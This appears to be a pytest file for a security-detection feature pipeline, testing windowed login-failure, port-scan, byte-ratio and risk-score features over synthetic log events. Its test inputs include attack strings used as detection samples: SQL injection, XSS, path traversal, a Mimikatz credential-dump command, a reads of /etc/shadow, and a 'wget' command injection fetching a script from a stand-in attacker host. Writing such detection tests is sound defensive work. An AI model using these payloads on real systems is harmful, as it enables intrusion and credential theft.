"""Feature engineering tests (17-feature contract + rolling 5-minute windows)."""

from __future__ import annotations

from datetime import datetime, timedelta
from typing import Any

from app.core.constants import FEATURE_NAMES
from app.services.features import (
    compute_features,
    dest_port_risk,
    suspicious_process_score,
    web_attack_score,
)

T0 = datetime(2026, 3, 16, 10, 0, 0)


def make_event(seconds: float, **overrides: Any) -> dict[str, Any]:
    event: dict[str, Any] = {
        "timestamp": T0 + timedelta(seconds=seconds),
        "source_type": "auth",
        "host": "web-01",
        "user": None,
        "source_ip": "203.0.113.50",
        "dest_ip": "10.10.1.20",
        "dest_port": 22,
        "protocol": "ssh",
        "process": None,
        "action": "failed_login",
        "bytes_in": 0.0,
        "bytes_out": 0.0,
        "duration_sec": 0.0,
        "message": "",
        "raw": "",
        "severity_hint": None,
    }
    event.update(overrides)
    return event


def test_feature_contract_has_seventeen_features_and_preserves_order() -> None:
    assert len(FEATURE_NAMES) == 17
    features = compute_features([make_event(0)])
    assert len(features) == 1
    assert list(features[0].keys()) == list(FEATURE_NAMES)


def test_compute_features_handles_empty_input() -> None:
    assert compute_features([]) == []


def test_failed_logins_are_counted_inside_a_five_minute_window() -> None:
    events = [
        make_event(0, action="failed_login"),
        make_event(60, action="failed_login"),
        make_event(120, action="failed_login"),
        # 300 seconds after the first failure => still inside the window (boundary).
        make_event(300, action="failed_login"),
        # 311 seconds after the first => only the first failure has expired.
        make_event(311, action="failed_login"),
        make_event(420, action="failed_login"),
        # 621 seconds after the start => only 420 and 621 remain.
        make_event(621, action="failed_login"),
    ]
    features = compute_features(events)
    assert [item["failed_logins_5m"] for item in features] == [1.0, 2.0, 3.0, 4.0, 4.0, 4.0, 2.0]


def test_failures_from_different_source_ips_do_not_mix() -> None:
    events = [
        make_event(0, source_ip="203.0.113.50"),
        make_event(10, source_ip="203.0.113.51"),
        make_event(20, source_ip="203.0.113.50"),
    ]
    features = compute_features(events)
    assert [item["failed_logins_5m"] for item in features] == [1.0, 1.0, 2.0]


def test_out_of_order_input_still_gets_chronological_windows() -> None:
    events = [
        make_event(60, action="failed_login"),
        make_event(0, action="failed_login"),
        make_event(120, action="login_success", user="deploy"),
    ]
    features = compute_features(events)
    # Results stay aligned with the input order.
    assert [item["failed_logins_5m"] for item in features] == [2.0, 1.0, 2.0]
    assert features[2]["login_success_after_fail"] == 0.0  # only two prior failures (threshold is 3)


def test_login_success_after_failed_attempts() -> None:
    events = [
        make_event(0, action="failed_login"),
        make_event(10, action="failed_login"),
        make_event(20, action="failed_login"),
        make_event(30, action="failed_login"),
        make_event(40, action="login_success", user="deploy"),
        make_event(50, action="login_success", user="deploy"),
    ]
    features = compute_features(events)
    assert [item["login_success_after_fail"] for item in features] == [0.0, 0.0, 0.0, 0.0, 1.0, 1.0]


def test_port_scan_features_track_distinct_ports_and_destinations() -> None:
    events = [
        make_event(0, source_ip="192.0.2.77", dest_ip="10.10.2.15", dest_port=21, action="connection_blocked"),
        make_event(5, source_ip="192.0.2.77", dest_ip="10.10.2.15", dest_port=22, action="connection_blocked"),
        make_event(10, source_ip="192.0.2.77", dest_ip="10.10.2.15", dest_port=22, action="connection_blocked"),
        make_event(15, source_ip="192.0.2.77", dest_ip="10.10.2.20", dest_port=445, action="connection_blocked"),
        make_event(320, source_ip="192.0.2.77", dest_ip="10.10.2.30", dest_port=3389, action="connection_blocked"),
    ]
    features = compute_features(events)
    assert [item["distinct_dest_ports_5m"] for item in features] == [1.0, 2.0, 2.0, 3.0, 1.0]
    assert [item["distinct_destinations_5m"] for item in features] == [1.0, 1.0, 1.0, 2.0, 1.0]


def test_connection_count_counts_repeats_to_same_destination_endpoint() -> None:
    events = [
        make_event(0, action="flow", dest_ip="203.0.113.99", dest_port=443, bytes_out=40_000),
        make_event(20, action="flow", dest_ip="203.0.113.99", dest_port=443, bytes_out=50_000),
        make_event(40, action="flow", dest_ip="203.0.113.99", dest_port=8443, bytes_out=50_000),
        make_event(60, action="flow", dest_ip="203.0.113.100", dest_port=443, bytes_out=50_000),
    ]
    features = compute_features(events)
    assert [item["connection_count_5m"] for item in features] == [1.0, 2.0, 1.0, 1.0]


def test_unique_users_auth_ratio_and_privileged_action() -> None:
    events = [
        make_event(0, action="failed_login", user="admin"),
        make_event(10, action="failed_login", user="root"),
        make_event(20, action="failed_login", user="admin"),
        make_event(30, action="privileged_command", user="deploy", process="sudo", message="sudo: deploy : COMMAND=/bin/bash -c 'chmod +x /tmp/.x'"),
    ]
    features = compute_features(events)
    assert [item["unique_users_5m"] for item in features] == [1.0, 2.0, 2.0, 3.0]
    assert features[2]["auth_failure_ratio_5m"] == 1.0
    assert features[3]["privileged_action"] == 1.0
    assert features[3]["suspicious_process_score"] == 1.0


def test_privileged_action_detects_sudo_prefix_in_message_or_process() -> None:
    events = [
        make_event(0, action="flow", process=None, message="sudo: alice : TTY=pts/0 ; COMMAND=/bin/cat /etc/shadow"),
        make_event(10, action="flow", process="sudo", message="alice ran a command"),
        make_event(20, action="sudo", process="bash", message="elevated"),
        make_event(30, action="flow", process="nginx", message="GET /index.html"),
    ]
    features = compute_features(events)
    assert [item["privileged_action"] for item in features] == [1.0, 1.0, 1.0, 0.0]


def test_byte_volume_and_ratio_features() -> None:
    exfil = make_event(0, action="flow", source_ip="10.10.1.20", bytes_in=2_500_000, bytes_out=940_000_000)
    tiny_in = make_event(10, action="flow", source_ip="10.10.1.20", bytes_in=0, bytes_out=50_000)
    huge_ratio = make_event(20, action="flow", source_ip="10.10.1.20", bytes_in=1_000, bytes_out=9_000_000)
    features = compute_features([exfil, tiny_in, huge_ratio])
    assert features[0]["bytes_out_mb"] == 940.0
    assert features[0]["bytes_in_mb"] == 2.5
    assert features[0]["out_in_ratio"] == 100.0  # capped at 100
    # bytes_in below 10,000 is floored to 10,000 to keep the ratio meaningful
    assert features[1]["out_in_ratio"] == 5.0
    # 9,000,000 / 10,000 => capped at 100
    assert features[2]["out_in_ratio"] == 100.0


def test_off_hours_and_external_source_flags() -> None:
    night = make_event(0, source_ip="203.0.113.50").copy()
    night["timestamp"] = datetime(2026, 3, 16, 2, 30, 0)
    evening = make_event(0, source_ip="10.10.1.20").copy()
    evening["timestamp"] = datetime(2026, 3, 16, 22, 5, 0)
    workday = make_event(0, source_ip="10.10.1.20").copy()
    workday["timestamp"] = datetime(2026, 3, 16, 10, 5, 0)
    features = compute_features([night, evening, workday])
    assert [item["off_hours"] for item in features] == [1.0, 1.0, 0.0]
    assert [item["external_source"] for item in features] == [1.0, 0.0, 0.0]


def test_duration_and_port_risk_are_exposed_as_features() -> None:
    events = [
        make_event(0, action="flow", dest_port=22, duration_sec=540.5),
        make_event(10, action="flow", dest_port=None, duration_sec=0),
        make_event(20, action="flow", dest_port=54321, duration_sec=3),
    ]
    features = compute_features(events)
    assert features[0]["duration_sec"] == 540.5
    assert features[0]["dest_port_risk"] == 0.80
    assert features[1]["dest_port_risk"] == 0.10
    assert features[2]["dest_port_risk"] == 0.45


def test_dest_port_risk_helper() -> None:
    assert dest_port_risk(None) == 0.10
    assert dest_port_risk(3389) > dest_port_risk(443)
    assert dest_port_risk(65000) == 0.45


def test_suspicious_process_score_tiers() -> None:
    assert suspicious_process_score(None) == 0.0
    assert suspicious_process_score("nginx -g daemon") == 0.0
    assert suspicious_process_score("sudo /bin/bash -c 'chmod +x /tmp/x'") == 1.0
    assert suspicious_process_score("powershell -NoProfile -File update.ps1") == 0.5
    assert suspicious_process_score("cmd.exe /c dir") == 0.5
    assert suspicious_process_score("mimikatz sekurlsa::logonpasswords") == 1.0


def test_web_attack_score_tiers() -> None:
    assert web_attack_score(None) == 0.0
    assert web_attack_score("GET /catalog.php?id=7 HTTP/1.1") == 0.0
    assert web_attack_score("GET /catalog.php?id=7' UNION SELECT username,password FROM users--") == 0.6
    assert web_attack_score("GET /?q=<script>alert(1)</script> UNION SELECT 1") == 1.0
    assert web_attack_score("tool=sqlmap/1.7") == 0.6
    assert web_attack_score("../../etc/passwd") == 1.0  # matches both traversal patterns
    assert web_attack_score("x; wget http://evil.example/a.sh") == 0.6
